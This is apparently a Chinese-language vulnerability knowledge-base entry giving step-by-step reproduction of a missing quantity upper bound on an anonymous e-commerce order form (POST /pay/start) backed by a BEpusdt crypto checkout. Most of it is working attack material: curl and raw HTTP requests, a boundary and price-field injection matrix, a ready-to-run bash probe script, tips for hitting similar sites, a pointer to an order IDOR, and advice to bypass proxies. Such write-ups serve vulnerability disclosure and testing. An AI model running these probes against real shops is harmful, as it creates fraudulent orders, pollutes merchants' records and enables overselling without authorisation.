# aishop 类代充站 POST /pay/start quantity 无上限（超库存/超声明上限建单）

## 一、适用产品 / 指纹

- 自研代充 / 兑换凭证商城：Express 渲染的传统多页站（`x-powered-by: Express`）+ nginx 前置；下单走**表单** `POST /pay/start`，不经过 JSON API。
- 收银台是**独立子域** `bepusdt.<主域>`（BEpusdt 网关），建单后 303 跳 `/pay/checkout/<18位 trade_id>`。
- 订单回读面（两套，互不依赖）：
  - 主站 `GET /user/index/query?tradeNo=<商户订单号>`：命中约 70.1KB 渲染完整订单详情；不存在号约 69.6KB「订单不存在或订单号有误」（该站恒 200，必须看正文与字节数）。
  - 收银台 `POST /api/v1/pay/info {"trade_id":"<18位>"}`：零凭据返回权威 `money`/`fiat`/`actual_amount`/`status`/`order_id`/`token`。
- 商品页形态：`/products/<slug>`，HTML 里同时带 `commodityId`、`displayPrice`、库存数与数量输入框 `min/max`，以及批发阶梯价表。**页面上的 max 只是前端声明，不代表服务端校验。**

## 二、前置条件

1. 目标主站与收银台子域 443 可达。
2. **零账号 / 零 Cookie / 零 Authorization** 即可建单（匿名下单）。
3. 邮箱只需形如 `x@example.com` 的自建地址，服务端不校验可达性/格式真实性（不发送任何邮件）。
4. 一个真实在售 `commodityId` 与 `payType` 枚举值（从商品页 HTML 现取，勿抄死值；`payType` 形如 `usdt.xlayer`、`usdt.trcontrol channel0`）。
5. 网络：`curl -sk --noproxy '*'` 直连。该类域流量通常不进平台代理录制，走代理会被边缘改写 / 截断，是本案第一号假阴性来源。

## 三、复现步骤

### 0) 取商品页真值（一切判据的标尺）

```bash
H='https://<MERCHANT_HOST>'
curl -sS -k --noproxy '*' "$H/products/<slug>" -o prod.html
grep -oE 'commodityId[^,;&]{0,20}|displayPrice[^,;&]{0,20}|max="?[0-9]+|库存[^<]{0,20}|value="[0-9]+"' prod.html | sort -u
```

记录四项：`commodityId`、`displayPrice`、页面声明的 `max`、页面显示库存。三者后面都要用来对照。

### 1) 合法基线（一条定生死）

```http
POST /pay/start HTTP/1.1
Host: <MERCHANT_HOST>
Content-Type: application/x-www-form-urlencoded

commodityId=<ID>&email=baseline@example.com&quantity=1&payType=<PAYTYPE>
```

期望：`303 See Other`，`Location: https://bepusdt.<主域>/pay/checkout/<18位trade_id>`。

用收银台零凭据回读权威金额：

```http
POST /api/v1/pay/info HTTP/1.1
Host: bepusdt.<主域>
Content-Type: application/json

{"trade_id":"<18位trade_id>"}
```

期望 200：

```json
{"data":{"money":"115","fiat":"CNY","actual_amount":"17.24","name":"<商品名>","status":1,"order_id":"AI<秒级时间戳+6位随机>","token":"<USDT收款地址>"}}
```

判据：`money` 必须等于商品页 `displayPrice`；不等就先怀疑抓错商品/通道，别急着判漏洞。

### 2) 上限对照（证明计价链路本身正确）

```bash
curl -sS -k --noproxy '*' -i -X POST "$H/pay/start" \
  -d "commodityId=<ID>&email=cap110@example.com&quantity=110&payType=<PAYTYPE>"
# → 303，随后 pay/info → money = 110 × 阶梯单价（本例 110×112 = 12320）
```

这一步的作用是拿到「阶梯价 × 数量」的正确算式，后面越限单必须严格等于它，否则是计价错误而不是数量问题。

### 3) 主判据：越限数量仍被服务端接受并落库

```bash
# quantity = 页面 max + 1，且同时大于商品页显示库存
curl -sS -k --noproxy '*' -i -X POST "$H/pay/start" \
  -d "commodityId=<ID>&email=qty_over@example.com&quantity=111&payType=<PAYTYPE>"
# 期望 303 → Location .../pay/checkout/<trade_id>
```

```bash
curl -sS -k --noproxy '*' -X POST "https://bepusdt.<主域>/api/v1/pay/info" \
  -H 'Content-Type: application/json' -d '{"trade_id":"<上一步trade_id>"}'
# 期望 200：money = 111 × 阶梯单价（本例 12432），status=1（等待付款），order_id 真实
```

再回主站订单面确认「不是下游展示差异」：

```bash
curl -sS -k --noproxy '*' "$H/user/index/query?tradeNo=<order_id>" -o q.html
grep -oE '¥[0-9,]+|支付确认中|待支付|已完成' q.html | sort -u
# 期望看到 ¥12,432 + 支付确认中
```

**判据（三条同时成立才算命中）：**
1. `POST /pay/start` 返回 303 且 Location 带新 `trade_id`（不是 4xx/5xx 模板页）；
2. `pay/info` 的 `money` 严格等于「阶梯单价 × 提交数量」，且 `status=1`、有 `order_id`；
3. 主站 `user/index/query` 能按该 `order_id` 读到同额订单。只看第 1 条会把「下游建单失败」误判为成功。

### 4) 上界形状测绘（把「缺上界」与「全不校验」区分开）

| quantity | 观测（本例） | 含义 |
|---|---|---|
| 1 / 110 | 303 + money=单价×数量 | 合法区 |
| 111 | 303 + money=12432 | **越限建单，主判据** |
| 999 | 502（应用层已放行，下游支付创建失败） | 应用层同样不拦 |
| 1000000000 / `abc` / `null` / `1.5` | 500 / 54B `{"code":500,"msg":"服务器内部错误","data":null}` | 类型/超大值在下游炸掉，不构成越限证据 |
| -1 / -111 / 0 / 0.5 | 303，但 money 恒等于 1 件价 | 负数/零被**钳为 1 件**，无负金额/零元单 |

结论写法：这是**单侧缺失（无上限）**，不是「quantity 完全未校验」。负数被钳制这一点必须写进去，否则容易被复核方推翻。

### 5) 计价字段阴性矩阵（防止把越限单误报成价差/零元单）

对同一条表单逐字段单变量注入 `=0.01`：`price`、`amount`、`unit_price`、`unitPrice`、`total`、`totalPrice`、`payAmount`、`money`；再叠加 `payType=wechat` 与三字段同时注入。

- 结果：全部 303 建单成功，但 `pay/info` 的 `money` **恒等于 1 件价**（本例 115）；`actual_amount` 只因同收款地址避撞递增 0.01（17.25→17.32）。
- 跨商品：`commodityId=35` → money=目录价 1300（正确）；`commodityId=999999/0/-1` → 404「商品不存在」。
- 结论：**计价全程服务端权威，客户端金额字段零影响**。本条不产生资损，只是数量校验缺失 ⇒ 定 low。

## 四、影响边界（如实表述）

- 可做到：匿名、无频控前置、批量创建**超出商品页声明 max 且超出显示库存**的待付订单，订单真实落库并生成可付款收银台（本例最高做到 111 件 ¥12,432；999 件已过应用层、止于下游支付创建 502）。
- 做不到：改价、零元单、负数金额、跨商品套利（8 组金额字段 + 跨 commodityId 全阴性）。
- 实际风险：① 超卖/超发（若库存与交付按 SKU 而非按数量扣减）；② 订单/对账数据污染与报表失真；③ 待付单堆积占位（配合无频控可放大）。
- 定级依据：仅「可批量下单超出库存/声明上限的校验缺失」，不产生价差，按 low 报，不夸大。

## 五、失败排查清单

| 现象 | 原因 |
|---|---|
| 403 / 空 body / TLS 断 / 000 | 走了平台或本机代理，必须 `--noproxy '*'`（或 requests `trust_env=False`） |
| `POST /pay/start` 返回 200 大页面 | 命中商品页错误模板（下游建单失败，如 502 分支），不是建单成功；判据只认 303 + Location |
| 303 但 `pay/info` 查不到 trade_id | trade_id 抄错（18 位 base62）或订单已过期清理 |
| `money` 与「单价×数量」不等 | 阶梯价档位没取对（本例 3件¥114 / 10件¥113 / 30件¥112）；先跑 quantity=1 与 quantity=110 两条基线校准 |
| `user/index/query` 恒 200 且字节数一样 | 该站恒 200，必须比对字节数三态（命中 ~70.1KB / 不存在 ~69.6KB / 空参 ~69.5KB） |
| quantity=-1 也返回 303 | 正常：负数被钳为 1 件，money=1 件价；这不是漏洞，别写成「负数金额」 |
| 打 `bepusdt.<主域>` 的 `/pay/start` | 建单入口在主站，收银台子域只有 `/pay/checkout/*` 与 `/api/v1/pay/info` |

## 六、一键复核脚本

```bash
#!/usr/bin/env bash
# 用法: bash aishop_qty_probe.sh https://<主站> <commodityId> <payType>
H=${1:?host}; CID=${2:?commodityId}; PT=${3:?payType}
C="https://bepusdt.$(echo "$H" | sed -e 's#https\?://##')"
J='Content-Type: application/json'
probe(){ # $1=quantity  $2=tag
  loc=$(curl -sS -k --noproxy '*' -o /dev/null -D - -X POST "$H/pay/start" \
        -d "commodityId=$CID&email=qty_$2@example.com&quantity=$1&payType=$PT" | tr -d '\r' | awk 'tolower($1)=="location:"{print $2}')
  tid=${loc##*/}
  printf 'qty=%-8s http_loc=%s\n' "$1" "${loc:-<none>}"
  [ -n "$tid" ] && [ -n "$loc" ] && curl -sS -k --noproxy '*' -X POST "$C/api/v1/pay/info" \
      -H "$J" -d "{\"trade_id\":\"$tid\"}" && echo
}
probe 1   base
probe 110 cap
probe 111 over
probe -1  neg
# 判据: qty=111 仍给出 checkout 且 money=111×阶梯单价 => 缺上限成立；
#       qty=-1 若 money=1 件价 => 负数被钳制（阴性对照，不是漏洞）。
```

## 七、同族复用提示

- 同类「Express 多页商城 + BEpusdt 收银台」目标：先看商品页 HTML 里的 `quantity min/max` 与库存，再直接把 `max+1` 打进表单入口；表单入口常比 JSON API 更少校验。
- 相关条目：`kb#27601`（Haze Card AI，`quantity` 无上限致订单金额线性放大，preview 层可测）；本条与其区别在于**是真实建单落库**且**计价正确、无价差**，只缺数量上界。
- 同类站点的订单读面若为零鉴权（如 `kb#28009` aishop 订单 IDOR），可共用同一 `tradeNo`/`order_id` 做落库核对。